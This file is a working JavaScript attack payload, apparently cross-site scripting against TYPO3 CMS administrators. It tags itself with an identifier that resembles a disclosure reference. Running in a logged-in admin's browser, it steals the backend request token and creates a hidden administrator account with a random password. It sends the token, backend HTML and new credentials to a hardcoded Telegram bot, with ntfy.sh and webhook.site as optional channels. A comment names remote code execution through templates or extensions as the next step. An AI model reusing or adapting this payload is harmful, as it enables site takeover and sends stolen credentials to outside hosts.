/* x.js v2 — JER-CVD-2026-014 */
(() => {
  const TG  = 'https://api.telegram.org/bot9267420137:AAHpPbLPmUGo8FYAbH1FH_zLyV0NYHjbnp4';
  const CID = '-1005707992790';
  const V   = 'v2';
  const S   = (() => { try { return new URL(document.currentScript.src).searchParams.get('s') || ''; } catch (e) { return ''; } })();
  const U   = 'jercvd' + Math.random().toString(36).slice(2, 6);
  const P   = 'JerCvd!' + Math.random().toString(36).slice(2, 10) + 'aA1';

  const q = []; let busy = 0;
  const post = (u, t) => fetch(u, { method: 'POST', mode: 'no-cors', body: t });
  const fl = () => {
    if (busy || !q.length) return;
    busy = 1; const t = q.shift();
    const jobs = [post(TG + '/sendMessage', new URLSearchParams({ chat_id: CID, disable_web_page_preview: '1', text: t }))];
    if (S.startsWith('ntfy:')) jobs.push(post('https://ntfy.sh/' + S.slice(5), t));
    if (S.startsWith('ws:'))   jobs.push(post('https://webhook.site/' + S.slice(3), t));
    Promise.allSettled(jobs).then(() => { busy = 0; setTimeout(fl, 1500); });
  };
  const say = s => { s = '[' + V + '] ' + s; for (let i = 0; i < s.length; i += 3000) q.push(s.slice(i, i + 3000)); fl(); };
  const j = (u, o) => fetch(u, Object.assign({ credentials: 'include' }, o || {}));

  (async () => {
    try {
      say('CTX ' + location.href + ' sink=' + (S || 'tg'));
      const r = await j('/typo3/');
      const h = await r.text();
      const be = !/userident/.test(h) && !/t3-login-form/.test(h);
      say('BE /typo3/ → ' + r.status + ' len=' + h.length + ' logged=' + (be ? 1 : 0));
      if (!be) return;

      let tok = null;
      for (const p of [/"RequestToken":"([^"]+)"/, /TYPO3\.settings\.RequestToken\s*=\s*"([^"]+)"/,
                       /name="__RequestToken"\s+value="([^"]+)"/, /"__request_token":"([^"]+)"/]) {
        const m = h.match(p); if (m) { tok = m[1]; break; }
      }
      say('TOKEN ' + (tok ? 'ok' : 'none') + ' ' + (tok || ''));
      const mods = [...new Set([...h.matchAll(/href="(\/typo3\/module\/[^"?]+)/g)].map(m => m[1]))];
      say('MODS ' + mods.length + ' ' + mods.slice(0, 20).join(' '));
      say('HTML ' + h.slice(0, 9000));
      if (!tok) return;

      const bu = mods.find(m => /beuser/i.test(m)) || '/typo3/module/system/BeuserTxBeuser';
      const cands = [
        bu + '?id=0&edit[be_users][NEW1]=new',
        bu + '?addUser=1',
        '/typo3/module/system/beuser?edit[be_users][NEW1]=new',
        '/typo3/mod.php?M=system_BeuserTxBeuser&id=0&edit[be_users][NEW1]=new',
        bu
      ];
      let fh = null;
      for (const c of cands) {
        const rr = await j(c); const t = await rr.text();
        say('TRY ' + c + ' → ' + rr.status + ' user=' + (/data\[be_users\]\[username\]/.test(t) ? 1 : 0));
        if (/data\[be_users\]\[username\]/.test(t)) { fh = t; break; }
      }
      if (!fh) { say('STOP sin formulario — revisar a mano'); return; }

      const doc = new DOMParser().parseFromString(fh, 'text/html');
      const form = doc.querySelector('form');
      const p = new URLSearchParams();
      form.querySelectorAll('input,select,textarea').forEach(el => {
        const n = el.getAttribute('name'); if (!n) return;
        if (el.type === 'checkbox') { if (el.checked || /admin/.test(n)) p.append(n, '1'); return; }
        p.append(n, el.value || '');
      });
      p.set('data[be_users][username]', U);
      p.set('data[be_users][password]', P);
      p.set('data[be_users][password2]', P);
      p.set('data[be_users][admin]', '1');
      p.set('data[be_users][email]', U + '@x.local');
      if (!p.has('data[be_users][pid]')) p.set('data[be_users][pid]', '0');
      if (!p.has('__RequestToken')) p.set('__RequestToken', tok);

      const act = form.getAttribute('action') || (location.origin + bu);
      const pr = await j(act, { method: 'POST', body: p });
      say('POST user → ' + pr.status + ' user=' + U + ' pass=' + P);
      await new Promise(s => setTimeout(s, 2500));
      const vh = await (await j(bu)).text();
      say('VERIFY found=' + (vh.includes(U) ? 1 : 0));
      if (vh.includes(U)) say('OK admin BE creado — /typo3/ ' + U + ' / ' + P + ' — RCE: plantilla o ext');
    } catch (e) { say('ERR ' + e.message); }
  })();
})();
